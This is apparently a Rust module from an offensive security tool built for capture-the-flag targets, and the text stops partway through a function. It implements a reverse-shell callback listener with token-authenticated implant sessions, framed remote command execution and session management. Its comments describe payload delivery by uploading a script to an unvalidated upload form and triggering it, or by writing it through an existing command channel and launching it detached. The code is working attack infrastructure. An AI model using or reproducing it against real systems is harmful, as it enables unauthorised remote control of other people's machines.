//! 反弹回连引擎臂（CS——反弹执行件回连的接受面 + 会话控制面）。
//!
//! 得分物（flag）之外的第二种交付物：靶站无得分物时，打榜产物 = 一个可
//! 操作的反弹 shell。三件套——
//! - **监听**：`<data>/cshell.json` 欲态 + supervisor 线程（`cs_server_tick`）
//!   维护 `TcpListener`（estop 即刻解绑、release 复原——载荷分发服务同款
//!   形态；在册会话是既有连接资源，不随监听解绑而断）；
//! - **协议 GC1**（长度前缀切帧）：执行件回连后发问候行
//!   `GC1 <token> <identity>\n`（token 常时比对——监听面不被扫描器白嫖）；
//!   控制面每命令一行 `<cmd>\n`；执行件回结果帧
//!   `GC2 <exit> <len>\n` + len 字节输出（输出正文不带协议标记——命令输出
//!   再像协议也不会误切）；
//! - **投放**：语言包 `cs.tmpl`（占位符 `{callback_host}` `{callback_port}`
//!   `{token}`）两种投放形态——http-drop（multipart 投送到无校验上传面 +
//!   GET 触发，Web 容器解析运行）/ exec-drop（经执行通道写入目标侧 + 后台
//!   脱管拉起——已有命令执行面时的进程形态，不占 Web worker）。
//!
//! 会话是活连接资源——进程内存态不落盘（重启丢会话 = 诚实边界：执行件
//! 仍在目标侧，重触发即重建）。cs_exec 同步阻塞单发（会话内 io 锁串行）；
//! 长任务走 entry_exec/缴获链，不拿回连面当长任务承载面。

use std::collections::BTreeMap;
use std::io::{ErrorKind, Read as _, Write as _};
use std::net::{IpAddr, Shutdown, SocketAddr, TcpListener, TcpStream};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU32, Ordering};
use std::time::{Duration, Instant};

use parking_lot::Mutex;
use serde_json::{Value, json};

use super::{BD_SHELL_CMD, BD_SHELL_SH, BD_SHELLS, EXEC_CMD_CHARS_CAP, Engine};
use crate::http_client;
use crate::model::{
    self, CS_CMD_CHARS_CAP, CS_DEFAULT_PORT, CS_EXEC_OUTPUT_CAP, CS_EXEC_TIMEOUT_CAP_SECS,
    CS_FRAME_HEADER_BYTES_CAP, CS_FRAME_KEEP_BYTES, CS_FRAME_OUTPUT_BYTES_MAX,
    CS_GREETING_CHARS_CAP, CS_HANDSHAKE_CAP, CS_MAGIC_FRAME, CS_MAGIC_GREETING,
    CS_SERVER_SCHEMA_VERSION, CS_SESSIONS_CAP, CS_TEMPLATE_FILE, CS_WAIT_CAP_SECS, CsServerState,
    cs_launch_mode, event_type,
};
use crate::store::CsServerStore;
use crate::timeutil::now_ms;

/// 问候窗（秒——连接建立到问候行到齐；执行件侧 connect 超时 8s 同值）。
const CS_GREETING_SECS: u64 = 8;
/// 问候行字节帽（魔数 + token + 身份行；超帽 = 异端断链）。
const CS_GREETING_LINE_BYTES_CAP: usize = 1024;
/// 会话 socket 读超时（毫秒——截止窗轮询的阻塞上限）。
const CS_SESSION_READ_TIMEOUT_MS: u64 = 200;
/// 会话 socket 写超时（毫秒）。
const CS_SESSION_WRITE_TIMEOUT_MS: u64 = 5000;
/// 截止窗轮询退避（毫秒）。
const CS_POLL_MS: u64 = 10;
/// cs_wait 轮询步长（毫秒）。
const CS_WAIT_POLL_MS: u64 = 100;
/// cs_wait 缺省等待窗（秒——执行件触发到回连通常亚秒级）。
const CS_WAIT_DEFAULT_SECS: u64 = 30;
/// cs_exec 缺省超时（秒）。
const CS_EXEC_DEFAULT_TIMEOUT_SECS: u64 = 15;
/// cs.tmpl 渲染产物字节帽（exec-drop 形态 base64 后须进执行通道命令帽）。
const CS_RENDER_BYTES_CAP: usize = 4 * 1024;
/// http-drop 投送/触发请求总超时（毫秒——执行件先回固定长度确认体再
/// 回连，正常亚秒返回；目标侧不落盘/容器解析失败时按此窗收尾）。
const CS_HTTP_TOTAL_MS: u64 = 8000;
/// http-drop 地址字符帽。
const CS_HTTP_URL_CHARS_CAP: usize = 2048;
/// HTTP 响应体预览字符帽（结果面——整量取证走缴获链）。
const CS_HTTP_PREVIEW_CHARS: usize = 160;
/// cs_launch 等监听接管的兜底窗（毫秒——cs_listen 只登记欲态，supervisor
/// 下个周期才 bind；窗口内未接管 = 诚实拒不盲投）。
const CS_SERVE_WAIT_MS: u64 = 2000;
/// 解释器预检回显标记（目标侧 `command -v X && echo <标记>`）。
const CS_INTERP_OK: &str = "GCSH_OK";

// ---------------------------------------------------------------------------
// 纯函数（渲染/协议读切帧/校验——零引擎状态，测试直打）
// ---------------------------------------------------------------------------

/// 语言包 → 回连执行件投放查表（扩展 + 支持的投放形态）。
pub(crate) fn cs_lang_info(lang: &str) -> Option<(&'static str, &'static [&'static str])> {
    model::CS_LANG_LAUNCH
        .iter()
        .find(|e| e.0 == lang)
        .map(|e| (e.1, e.2))
}

/// cs.tmpl 渲染（cs_render/cs_launch 共用真相源）：占位符恰为三枚
/// `{callback_host}` `{callback_port}` `{token}`——缺一枚或多一枚都 loud 拒
/// （模板手编 typo 在投放前被看见，不带病上线）；值域由调用方先校验
/// （无引号/空白/花括号/反斜杠——直替进模板引号语境）。
pub(crate) fn cs_render_template(
    tmpl: &str,
    host: &str,
    port: u16,
    token: &str,
) -> Result<String, String> {
    let found = model::scan_placeholders(tmpl);
    for ph in &found {
        if !model::CS_PLACEHOLDERS.contains(&ph.as_str()) {
            return Err(format!(
                "cs.tmpl 含未知占位符 {{{ph}}}——只认 {{callback_host}}/{{callback_port}}/{{token}}"
            ));
        }
    }
    for want in model::CS_PLACEHOLDERS {
        if !found.iter().any(|p| p == want) {
            return Err(format!("cs.tmpl 缺占位符 {{{want}}}——三枚占位符必须齐备"));
        }
    }
    let port_s = port.to_string();
    let vars: BTreeMap<String, String> = [
        ("callback_host", host),
        ("callback_port", port_s.as_str()),
        ("token", token),
    ]
    .into_iter()
    .map(|(k, v)| (k.to_string(), v.to_string()))
    .collect();
    let rendered = model::render_placeholders(tmpl, &vars);
    if rendered.trim().is_empty() {
        return Err("cs.tmpl 渲染后为空——语言包模板损坏".to_string());
    }
    if rendered.len() > CS_RENDER_BYTES_CAP {
        return Err(format!(
            "cs.tmpl 渲染后 {} 字节超帽（≤{CS_RENDER_BYTES_CAP}）——执行件过大",
            rendered.len()
        ));
    }
    Ok(rendered)
}

/// 回连地址校验（直替进模板引号语境——无引号/空白/花括号/反斜杠；字面
/// IP 或域名，IPv6 字面方括号形态放行）。
pub(crate) fn cs_validate_host(raw: &str) -> Result<String, String> {
    let host = raw.trim();
    if host.is_empty() || host.chars().count() > 253 {
        return Err("callback_host 必须非空且 ≤253 字符".to_string());
    }
    if host
        .chars()
        .any(|c| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':' | '[' | ']')))
    {
        return Err(
            "callback_host 只放行字母数字与 . - : [ ]（回连地址直替进模板引号语境）".to_string(),
        );
    }
    Ok(host.to_string())
}

/// 回连 token 校验（执行件问候行按空格切分——token 不能含空白；模板引号
/// 语境——无引号/花括号/反斜杠）。
pub(crate) fn cs_validate_token(raw: &str) -> Result<String, String> {
    let token = raw.trim();
    if !(8..=64).contains(&token.chars().count()) {
        return Err("token 必须 8..=64 字符（回连预共享口令）".to_string());
    }
    if token
        .chars()
        .any(|c| !(c.is_ascii_alphanumeric() || matches!(c, '_' | '-')))
    {
        return Err("token 只放行字母数字与 _ -（问候行按空格切分）".to_string());
    }
    Ok(token.to_string())
}

/// 可选文本参数归一（trim；空串视同未给；字符帽）。
pub(crate) fn cs_text(raw: Option<&str>, field: &str, cap: usize) -> Result<String, String> {
    let v = raw.unwrap_or_default().trim();
    if v.is_empty() {
        return Err(format!("{field} 不能为空"));
    }
    if v.chars().count() > cap {
        return Err(format!(
            "{field} 超帽（≤{cap} 字符，现 {}）",
            v.chars().count()
        ));
    }
    Ok(v.to_string())
}

/// http-drop 文件名校验（进 multipart 头——无引号/控制字符；拒路径分隔
/// 符、隐藏形态与穿越形态）。
pub(crate) fn cs_validate_filename(raw: &str) -> Result<String, String> {
    let name = raw.trim();
    if name.is_empty() || name.chars().count() > 64 {
        return Err("filename 必须非空且 ≤64 字符".to_string());
    }
    if name.starts_with('.') || name.contains("..") {
        return Err("filename 不能以 . 开头或含 ..（防路径穿越/隐藏形态）".to_string());
    }
    if name.chars().any(|c| {
        c.is_control()
            || matches!(
                c,
                '/' | '\\' | '"' | '\'' | '?' | '#' | '%' | '<' | '>' | '|' | '*' | ':' | ';' | ','
            )
    }) {
        return Err("filename 含非法字符（拒路径分隔符/引号/控制字符/保留字符）".to_string());
    }
    Ok(name.to_string())
}

/// http-drop 表单字段校验（上传面的文件字段名——字母数字与 _ . -）。
pub(crate) fn cs_validate_field(raw: &str) -> Result<String, String> {
    let name = raw.trim();
    if name.is_empty() || name.chars().count() > 64 {
        return Err("field 必须非空且 ≤64 字符".to_string());
    }
    if name
        .chars()
        .any(|c| !(c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-')))
    {
        return Err("field 只放行字母数字与 _ . -".to_string());
    }
    Ok(name.to_string())
}

/// 目标 host（`IP` / `IP:port` / `scheme://IP[:port]/...` / `[v6]`）→ 字面 IP
/// （出口地址探测用；域名形态不解析——显式传 callback_host）。
pub(crate) fn cs_host_ip(host: &str) -> Option<IpAddr> {
    let h = host.trim();
    let h = match h.find("://") {
        Some(i) => &h[i + 3..],
        None => h,
    };
    let h = h.split(['/', '?', '#']).next().unwrap_or(h);
    let h = if h.starts_with('[') {
        h.trim_start_matches('[').split(']').next().unwrap_or(h)
    } else if h.matches(':').count() == 1 {
        h.split(':').next().unwrap_or(h)
    } else {
        h
    };
    h.trim().parse().ok()
}

/// 上传面回显里的落盘相对路径（`saved: uploads/x.php` → `uploads/x.php`）：
/// 回显带目录信息时触发地址按它拼；同目录回显/文件系统绝对路径不采信。
pub(crate) fn cs_trigger_from_echo(body: &str, filename: &str) -> Option<String> {
    let at = body.find(filename)?;
    let bytes = body.as_bytes();
    let path_char = |c: u8| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'.' | b'-' | b'/');
    let mut start = at;
    while start > 0 && path_char(bytes[start - 1]) {
        start -= 1;
    }
    let rel = &body[start..at + filename.len()];
    let rel = rel.strip_prefix("./").unwrap_or(rel);
    (rel.len() != filename.len() && !rel.starts_with('/')).then(|| rel.to_string())
}

/// 上传面同目录（去 query/fragment，截到最后一个 `/`）。
fn cs_upload_dir(url: &str) -> String {
    let bare = url.split(['?', '#']).next().unwrap_or(url);
    match bare.rfind('/') {
        Some(i) => bare[..=i].to_string(),
        None => format!("{url}/"),
    }
}

/// 身份行归一（控制字符压成空格 + 首尾空白 + 字符帽）。
fn cs_sanitize_identity(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut last_space = false;
    for c in raw.chars() {
        if c.is_control() {
            if !last_space {
                out.push(' ');
            }
            last_space = true;
            continue;
        }
        out.push(c);
        last_space = c == ' ';
    }
    let out = out.trim();
    if out.is_empty() {
        return "-".to_string();
    }
    out.chars().take(CS_GREETING_CHARS_CAP).collect()
}

/// 截止窗内读一段（WouldBlock/TimedOut 轮询退避；Ok(0) = 对端关闭）。
fn cs_read_chunk(
    stream: &mut TcpStream,
    chunk: &mut [u8],
    deadline: Instant,
) -> Result<usize, String> {
    loop {
        if Instant::now() >= deadline {
            return Err("回读超时".to_string());
        }
        match stream.read(chunk) {
            Ok(0) => return Err("对端关闭连接（目标侧执行件退出/链路断）".to_string()),
            Ok(n) => return Ok(n),
            Err(e) if matches!(e.kind(), ErrorKind::WouldBlock | ErrorKind::TimedOut) => {
                std::thread::sleep(Duration::from_millis(CS_POLL_MS));
            }
            Err(e) => return Err(format!("回读失败: {e}")),
        }
    }
}

/// 截止窗内读一行（`\n` 结尾；`tail` 累积行边界之后多读到的字节——跨
/// chunk 的帧边界不丢字节）。
fn cs_read_line(
    stream: &mut TcpStream,
    tail: &mut Vec<u8>,
    deadline: Instant,
    cap: usize,
) -> Result<String, String> {
    let mut chunk = [0u8; 1024];
    loop {
        if let Some(p) = tail.iter().position(|&b| b == b'\n') {
            let line: Vec<u8> = tail.drain(..=p).collect();
            return Ok(String::from_utf8_lossy(&line[..line.len() - 1])
                .trim_end_matches('\r')
                .to_string());
        }
        if tail.len() > cap {
            return Err("行超帽（不按行帧协议出牌——异端断链）".to_string());
        }
        let n = cs_read_chunk(stream, &mut chunk, deadline)?;
        tail.extend_from_slice(&chunk[..n]);
    }
}

/// 结果帧（`GC2 <exit> <len>\n` + len 字节输出）。
struct CsFrame {
    exit: i64,
    len: u64,
    body: Vec<u8>,
}

/// 读一帧：帧头行切词校验（恰三段 + 魔数 + 数值域）→ 正文按长度前缀
/// 补齐（先消费帧头行多读到的尾巴；帽内字节保留，帽外计数丢弃）。
fn cs_read_frame(io: &mut CsIo, deadline: Instant) -> Result<CsFrame, String> {
    let mut tail: Vec<u8> = Vec::new();
    let header = cs_read_line(
        &mut io.stream,
        &mut tail,
        deadline,
        CS_FRAME_HEADER_BYTES_CAP,
    )?;
    let mut parts = header.split(' ').filter(|s| !s.is_empty());
    let (magic, exit_s, len_s, extra) = (
        parts.next().unwrap_or_default(),
        parts.next(),
        parts.next(),
        parts.next(),
    );
    let Some((exit_s, len_s)) = exit_s.zip(len_s) else {
        return Err(format!(
            "帧头异端（应为 `{CS_MAGIC_FRAME} <exit> <len>`）: {header}"
        ));
    };
    if magic != CS_MAGIC_FRAME || extra.is_some() {
        return Err(format!(
            "帧头异端（应为 `{CS_MAGIC_FRAME} <exit> <len>`）: {header}"
        ));
    }
    let exit = exit_s
        .parse::<i64>()
        .map_err(|_| format!("帧头 exit 非数值: {header}"))?;
    let len = len_s
        .parse::<u64>()
        .ok()
        .filter(|l| *l <= CS_FRAME_OUTPUT_BYTES_MAX)
        .ok_or_else(|| format!("帧头 len 非法（0..={CS_FRAME_OUTPUT_BYTES_MAX}）: {header}"))?;
    let mut body: Vec<u8> = Vec::new();
    let mut got: u64 = tail.len() as u64;
    body.extend_from_slice(&tail[..tail.len().min(CS_FRAME_KEEP_BYTES)]);
    tail.clear();
    if got > len {
        return Err(format!("帧越界（声明 {len} 字节实收 {got}）——异端断链"));
    }
    let mut chunk = [0u8; 8192];
    while got < len {
        let n = cs_read_chunk(&mut io.stream, &mut chunk, deadline)?;
        got += n as u64;
        let room = CS_FRAME_KEEP_BYTES.saturating_sub(body.len());
        body.extend_from_slice(&chunk[..n.min(room)]);
    }
    Ok(CsFrame { exit, len, body })
}

/// 下发前清空线路残留（非阻塞排空——执行件额外输出/半截帧尾巴；不清 =
/// 下一发的帧头读切到脏字节）。
fn cs_drain(io: &mut CsIo) {
    if io.stream.set_nonblocking(true).is_err() {
        return;
    }
    let mut junk = [0u8; 4096];
    while matches!(io.stream.read(&mut junk), Ok(n) if n > 0) {}
    let _ = io.stream.set_nonblocking(false);
    let _ = io
        .stream
        .set_read_timeout(Some(Duration::from_millis(CS_SESSION_READ_TIMEOUT_MS)));
}

/// 对端是否已断（非阻塞 peek：EOF/复位 = 断；WouldBlock/有数据 = 活）。
fn cs_peer_gone(stream: &mut TcpStream) -> bool {
    if stream.set_nonblocking(true).is_err() {
        return false;
    }
    let mut b = [0u8; 1];
    let gone = match stream.peek(&mut b) {
        Ok(0) => true,
        Err(e) => matches!(
            e.kind(),
            ErrorKind::ConnectionReset
                | ErrorKind::ConnectionAborted
                | ErrorKind::BrokenPipe
                | ErrorKind::NotConnected
                | ErrorKind::UnexpectedEof
        ),
        _ => false,
    };
    let _ = stream.set_nonblocking(false);
    let _ = stream.set_read_timeout(Some(Duration::from_millis(CS_SESSION_READ_TIMEOUT_MS)));
    let _ = stream.set_write_timeout(Some(Duration::from_millis(CS_SESSION_WRITE_TIMEOUT_MS)));
    gone
}

/// 结果帧 → 回读文本（UTF-8 lossy + 字符帽；truncated = 触字节窗/字符帽）。
fn cs_frame_text(frame: &CsFrame) -> (String, bool) {
    let text = String::from_utf8_lossy(&frame.body);
    let total = text.chars().count();
    let truncated = frame.len > frame.body.len() as u64 || total > CS_EXEC_OUTPUT_CAP;
    let output = text.chars().take(CS_EXEC_OUTPUT_CAP).collect();
    (output, truncated)
}

/// 响应体预览（字符帽 + 控制字符压空格——结果面一行可读）。
fn cs_preview(body: &str) -> String {
    let flat: String = body
        .trim()
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .take(CS_HTTP_PREVIEW_CHARS)
        .collect();
    flat.trim().to_string()
}

// ---------------------------------------------------------------------------
// 会话与投放规格
// ---------------------------------------------------------------------------

/// 会话 io 面（stream + 最近活动毫秒——会话内串行互斥的粒度单元）。
struct CsIo {
    stream: TcpStream,
    last_seen_ms: u64,
}

/// 回连会话（进程内存态——活连接资源不落盘）。`io` 锁 = 该会话的在飞
/// 命令互斥（同会话命令串行，跨会话并行）；`shut` 是同一连接的克隆句柄，
/// 专供 cs_kill/清扫断链——不占 io 锁，在飞命令不挡断链；`closed` 是
/// 出册幂等闸（kill 与在飞命令断裂竞态同会话双触发——只发首个 CS_CLOSED）。
pub struct CsSession {
    pub cs_id: String,
    pub peer_ip: String,
    pub peer_port: u16,
    pub identity: String,
    pub connected_ms: u64,
    /// 入册序（cs_wait 基线判新——单调；重启归零）。
    pub seq: u64,
    pub cmds: AtomicU32,
    io: Mutex<CsIo>,
    shut: TcpStream,
    closed: AtomicBool,
}

impl CsSession {
    /// 列表投影（观测面——不含线路细节）。busy（io 锁被占 = 命令在飞）
    /// 时 idle 取 0——在飞本身就是当下活动；投影不阻塞（cs_kill/清扫凭
    /// 投影定位会话，在飞命令不挡断链）。
    fn project(&self, now: u64) -> Value {
        let (last, busy) = match self.io.try_lock() {
            Some(io) => (io.last_seen_ms, false),
            None => (now, true),
        };
        json!({
            "cs_id": self.cs_id,
            "peer": format!("{}:{}", self.peer_ip, self.peer_port),
            "peer_ip": self.peer_ip,
            "identity": self.identity,
            "age_secs": now.saturating_sub(self.connected_ms) / 1000,
            "idle_secs": now.saturating_sub(last) / 1000,
            "cmds": self.cmds.load(Ordering::SeqCst),
            "busy": busy,
        })
    }
}

/// 回连端点（渲染/投放共用：地址 + 口 + token）。
struct CsEndpoint {
    host: String,
    port: u16,
    token: String,
}

impl CsEndpoint {
    fn addr(&self) -> String {
        format!("{}:{}", self.host, self.port)
    }
}

/// cs_launch 入参（http-drop 与 exec-drop 两形态共用——形态由在场参数
/// 决定：url = http-drop；entry_id + path = exec-drop）。
pub struct CsLaunchSpec<'a> {
    pub lang: &'a str,
    pub callback_host: Option<&'a str>,
    pub callback_port: Option<u16>,
    pub token: Option<&'a str>,
    pub url: Option<&'a str>,
    pub field: Option<&'a str>,
    pub filename: Option<&'a str>,
    pub trigger_url: Option<&'a str>,
    pub entry_id: Option<&'a str>,
    pub path: Option<&'a str>,
    pub shell: Option<&'a str>,
    pub timeout_secs: Option<u64>,
}

// ---------------------------------------------------------------------------
// 监听面（supervisor tick / 握手 / 清扫）
// ---------------------------------------------------------------------------

impl Engine {
    /// 回连监听状态读取（mtime 缓存——supervisor tick 高频；缺席 = None）。
    /// 读取成功即清 cs_state_err（恢复信号——任何调用方读到成功都算）。
    fn cs_state_cached(&self) -> Result<Option<CsServerState>, String> {
        let p = self.require_data_dir()?;
        let path = p.cshell_server_file();
        if !path.is_file() {
            self.cs_state_err.lock().take();
            return Ok(None);
        }
        let mt = std::fs::metadata(&path)
            .and_then(|m| m.modified())
            .map_err(|e| format!("回连监听状态 mtime 读取失败: {e}"))?;
        {
            let cache = self.cs_state_cache.lock();
            if let Some((t, s)) = cache.as_ref()
                && *t == mt
            {
                self.cs_state_err.lock().take();
                return Ok(Some(s.clone()));
            }
        }
        let Some(s) = CsServerStore::load(&path)? else {
            // 读-写竞态（在场检查后文件消失）——同缺席语义，下周期重试。
            self.cs_state_err.lock().take();
            return Ok(None);
        };
        self.cs_state_err.lock().take();
        *self.cs_state_cache.lock() = Some((mt, s.clone()));
        Ok(Some(s))
    }

    /// 监听在位时的实际口（None = 未监听）。
    fn cs_serving_port(&self) -> Option<u16> {
        self.cs_listener
            .lock()
            .as_ref()
            .and_then(|l| l.local_addr().ok())
            .map(|a| a.port())
    }

    /// 监听面错误一次性投影（supervisor 逐 tick 重试——同一错误只注记
    /// 一次；成功绑定时清除）。
    fn cs_set_bind_err(&self, msg: String) {
        let mut err = self.cs_bind_err.lock();
        if err.as_deref() == Some(msg.as_str()) {
            return;
        }
        let note = msg.clone();
        *err = Some(msg);
        drop(err);
        self.startup_notes
            .lock()
            .push(format!("回连监听（下周期重试）: {note}"));
    }

    /// 回连监听 supervisor tick（gouchen-cshell 线程周期 + 测试同步调）：
    /// 欲态 = 状态文件 enabled 且非急停；estop 即刻解绑（状态保持，release
    /// 后下个周期复原）；bind 失败一次性注记（cs_status/bind_err 可见，下
    /// 周期重试）；状态**读取**失败不停在位监听（瞬时句柄常态——投影
    /// cs_status/state_err，读取恢复自愈；文件真被删走 = Ok(None) 正常解绑）；
    /// 在位时 accept 泵——握手逐连接独立线程（并发帽
    /// {CS_HANDSHAKE_CAP}），监听锁内只做非阻塞 accept。末尾清扫死会话
    /// （对端先断的连接出册——cs_list 不留幽灵行）。
    ///
    /// 「未监听且不欲监听」= 稳态不是迁移：不发迁移事件（迁移事件只在
    /// 真实起停时各发一次——事件面不给审计流灌重复噪声）。
    pub fn cs_server_tick(self: &Arc<Self>) {
        let estop = self.estop.load(Ordering::SeqCst);
        let desired: Option<u16> = if estop {
            None
        } else {
            match self.cs_state_cached() {
                Ok(s) => s.filter(|s| s.enabled).map(|s| s.port),
                Err(e) => {
                    // 读失败 ≠ 欲态消失：在位监听保持不动（Windows AV/索引器
                    // 瞬时句柄是常态——读错解绑重绑 = 监听面翻动 + stopped/
                    // listening 事件对噪声；下周期读取恢复自愈）。文件真被
                    // 删走 = Ok(None) 走正常解绑，不受此臂。投影进 state_err
                    // （不占 bind_err——两族分开，cs_ensure_serving 只看
                    // bind 失败，读失败期间投放由端点解析臂诚实拒）。
                    let msg = format!("回连监听状态读取失败: {e}");
                    let mut err = self.cs_state_err.lock();
                    if err.as_deref() != Some(msg.as_str()) {
                        *err = Some(msg);
                    }
                    drop(err);
                    self.cs_listener
                        .lock()
                        .as_ref()
                        .and_then(|l| l.local_addr().ok())
                        .map(|a| a.port())
                }
            }
        };
        let accepted: Vec<(TcpStream, SocketAddr)> = {
            let mut guard = self.cs_listener.lock();
            let current = guard
                .as_ref()
                .and_then(|l| l.local_addr().ok())
                .map(|a| a.port());
            let satisfied = match (desired, current) {
                (None, None) => true,
                (Some(want), Some(have)) => want == have,
                _ => false,
            };
            if !satisfied {
                *guard = None;
                match desired {
                    Some(port) => match TcpListener::bind(("0.0.0.0", port)) {
                        Ok(l) => {
                            let _ = l.set_nonblocking(true);
                            *guard = Some(l);
                            self.cs_bind_err.lock().take();
                            self.key_event(
                                event_type::CS_SERVER,
                                None,
                                json!({ "action": "listening", "port": port }),
                            );
                        }
                        Err(e) => {
                            self.cs_set_bind_err(format!("bind 0.0.0.0:{port} 失败: {e}"));
                        }
                    },
                    None => self.key_event(
                        event_type::CS_SERVER,
                        None,
                        json!({ "action": if estop { "estop_unbound" } else { "stopped" } }),
                    ),
                }
            }
            let mut out = Vec::new();
            if let Some(l) = guard.as_ref() {
                // WouldBlock = 队列空（非阻塞监听）；其他错误下周期再见。
                while let Ok(conn) = l.accept() {
                    out.push(conn);
                    if out.len() >= CS_HANDSHAKE_CAP {
                        break;
                    }
                }
            }
            out
        };
        for (stream, peer) in accepted {
            self.cs_spawn_handshake(stream, peer);
        }
        self.cs_sweep_dead();
    }

    /// 受理连接 → 握手线程（并发帽：在途握手数达帽直接丢弃——8s 问候窗
    /// 内的连接洪泛不撑爆线程）。
    fn cs_spawn_handshake(self: &Arc<Self>, stream: TcpStream, peer: SocketAddr) {
        if self.cs_handshakes.load(Ordering::SeqCst) >= CS_HANDSHAKE_CAP as u64 {
            self.cs_reject("handshake-cap", &peer);
            return;
        }
        self.cs_handshakes.fetch_add(1, Ordering::SeqCst);
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-cs-hs".to_string())
            .spawn(move || {
                engine.cs_handle_conn(stream, peer);
                engine.cs_handshakes.fetch_sub(1, Ordering::SeqCst);
            });
        if spawned.is_err() {
            self.cs_handshakes.fetch_sub(1, Ordering::SeqCst);
            self.cs_reject("thread-spawn-failed", &peer);
        }
    }

    /// 拒绝计数 + 最近原因（诊断面——「执行件为什么不回连」的现场）。
    fn cs_reject(&self, reason: &str, peer: &SocketAddr) {
        self.cs_rejected.fetch_add(1, Ordering::SeqCst);
        *self.cs_reject_last.lock() = Some(format!("{reason}@{peer}"));
    }

    /// 单连接握手（握手线程内）：读问候行 → 魔数/token 常时比对 → 会话帽
    /// → 入册 + 事件。任何一步不过 = 静默丢弃（不给探测者信息差——原因
    /// 只进本地诊断面 cs_status.reject_last）。
    fn cs_handle_conn(&self, mut stream: TcpStream, peer: SocketAddr) {
        // Windows 受理连接继承监听 nonblocking——显式回阻塞 + 超时轮询。
        let _ = stream.set_nonblocking(false);
        let _ = stream.set_nodelay(true);
        let _ = stream.set_read_timeout(Some(Duration::from_millis(CS_SESSION_READ_TIMEOUT_MS)));
        let _ = stream.set_write_timeout(Some(Duration::from_millis(CS_SESSION_WRITE_TIMEOUT_MS)));
        let deadline = Instant::now() + Duration::from_secs(CS_GREETING_SECS);
        let mut tail = Vec::new();
        let Ok(greeting) =
            cs_read_line(&mut stream, &mut tail, deadline, CS_GREETING_LINE_BYTES_CAP)
        else {
            return;
        };
        let token = self
            .cs_state_cached()
            .ok()
            .flatten()
            .map(|s| s.token)
            .unwrap_or_default();
        let mut parts = greeting.splitn(3, ' ');
        let (magic, tok) = (
            parts.next().unwrap_or_default(),
            parts.next().unwrap_or_default(),
        );
        if magic != CS_MAGIC_GREETING {
            self.cs_reject("bad-magic", &peer);
            return;
        }
        if token.is_empty() || !Self::ct_eq(tok, &token) {
            self.cs_reject("token-mismatch", &peer);
            return;
        }
        if self.estop.load(Ordering::SeqCst) {
            self.cs_reject("estop", &peer);
            return;
        }
        let now = now_ms();
        let Ok(shut) = stream.try_clone() else {
            return;
        };
        let session = {
            let mut table = self.cs_sessions.lock();
            if table.len() >= CS_SESSIONS_CAP {
                drop(table);
                self.cs_reject("sessions-cap", &peer);
                return;
            }
            // 入册序在表锁内原子取号——并发握手 load→store 竞态不重号
            // （seq 单调 = cs_wait 基线判新的不变量）；取号与入册同锁界，
            // accepted_total 只数真入册（帽拒在取号之前短路）。
            let seq = self.cs_accepted.fetch_add(1, Ordering::SeqCst) + 1;
            let session = Arc::new(CsSession {
                cs_id: model::new_id("cs"),
                peer_ip: peer.ip().to_string(),
                peer_port: peer.port(),
                identity: cs_sanitize_identity(parts.next().unwrap_or_default()),
                connected_ms: now,
                seq,
                cmds: AtomicU32::new(0),
                io: Mutex::new(CsIo {
                    stream,
                    last_seen_ms: now,
                }),
                shut,
                closed: AtomicBool::new(false),
            });
            table.push(Arc::clone(&session));
            session
        };
        self.key_event(
            event_type::CS_CONNECTED,
            None,
            json!({
                "cs_id": session.cs_id,
                "peer": format!("{}:{}", session.peer_ip, session.peer_port),
                "identity": session.identity,
            }),
        );
    }

    /// 死会话清扫（对端先断：执行件空转自退/目标侧进程被杀/链路断）。
    /// 在飞命令的会话跳过（io 锁被占 = 活跃），下周期再看。
    fn cs_sweep_dead(&self) {
        let mut dead: Vec<Arc<CsSession>> = Vec::new();
        {
            let table = self.cs_sessions.lock();
            for s in table.iter() {
                if let Some(mut io) = s.io.try_lock()
                    && cs_peer_gone(&mut io.stream)
                {
                    dead.push(Arc::clone(s));
                }
            }
        }
        for s in dead {
            self.cs_drop(&s, "closed", None);
        }
    }

    /// 会话出册 + 断链（reason：killed=操作员断开 / transport=传输断裂 /
    /// closed=对端先断——审计面）。幂等：closed 闸保证同会话只发首个
    /// CS_CLOSED（kill 与在飞 exec 断裂竞态时第二臂短路——审计面不灌
    /// 重复事件；断链动作本身天然幂等）。
    fn cs_drop(&self, session: &Arc<CsSession>, reason: &str, detail: Option<&str>) {
        if session.closed.swap(true, Ordering::SeqCst) {
            return;
        }
        {
            let mut table = self.cs_sessions.lock();
            table.retain(|s| !Arc::ptr_eq(s, session));
        }
        let _ = session.shut.shutdown(Shutdown::Both);
        self.key_event(
            event_type::CS_CLOSED,
            None,
            json!({
                "cs_id": session.cs_id,
                "peer": format!("{}:{}", session.peer_ip, session.peer_port),
                "reason": reason,
                "detail": detail,
                "cmds": session.cmds.load(Ordering::SeqCst),
            }),
        );
    }

    /// 会话定位（session_id 缺省 = 唯一在册会话；零个/多个诚实拒——点名
    /// 不猜）。
    fn cs_find_session(&self, cs_id: Option<&str>) -> Result<Arc<CsSession>, String> {
        let table = self.cs_sessions.lock();
        match cs_id.map(str::trim).filter(|s| !s.is_empty()) {
            Some(id) => table
                .iter()
                .find(|s| s.cs_id == id)
                .cloned()
                .ok_or_else(|| format!("回连会话不存在: {id}（cs_list 查在册清单）")),
            None => match table.as_slice() {
                [only] => Ok(Arc::clone(only)),
                [] => Err("无在册回连会话——先 cs_launch 投放执行件 + cs_wait 等回连".to_string()),
                many => Err(format!(
                    "在册会话 {} 个——session_id 必须点名（cs_list 查清单）",
                    many.len()
                )),
            },
        }
    }
}

// ---------------------------------------------------------------------------
// 控制面（启停/状态/清单/等待/执行/断开/渲染/投放）
// ---------------------------------------------------------------------------

impl Engine {
    /// 回连监听开关（cs_listen 臂）：登记欲态（supervisor 下个周期接管
    /// bind——本臂不直接 bind）；token 首次启用生成；状态文件持久化 →
    /// 重启恢复上次启停态。停用 = 只解除监听（在册会话保留，cs_kill 逐个
    /// 断）。port 0 拒绝：执行件渲染回连地址要写死口。
    pub fn cs_listen(&self, enabled: bool, port: Option<u16>) -> Result<Value, String> {
        let p = self.require_data_dir()?;
        let mut s = self.cs_state_cached()?.unwrap_or(CsServerState {
